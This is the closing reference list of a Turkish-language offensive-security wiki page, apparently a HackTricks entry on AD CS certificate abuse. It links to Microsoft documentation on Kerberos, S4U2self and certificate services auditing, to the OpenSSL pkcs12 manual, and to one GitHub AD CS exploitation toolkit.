- [20] [Microsoft – Uygulama Havuzu Kimlikleri](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Microsoft – ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Microsoft Açık Belirtimleri – S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL – pkcs12 komutu](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – Denetim Sertifikasyon Hizmetleri](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – Olay 4768: Kerberos kimlik doğrulama bileti istendi](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft – Olay 4769: Kerberos hizmet bileti istendi](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – AD CS PowerShell istismar araç takımı](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
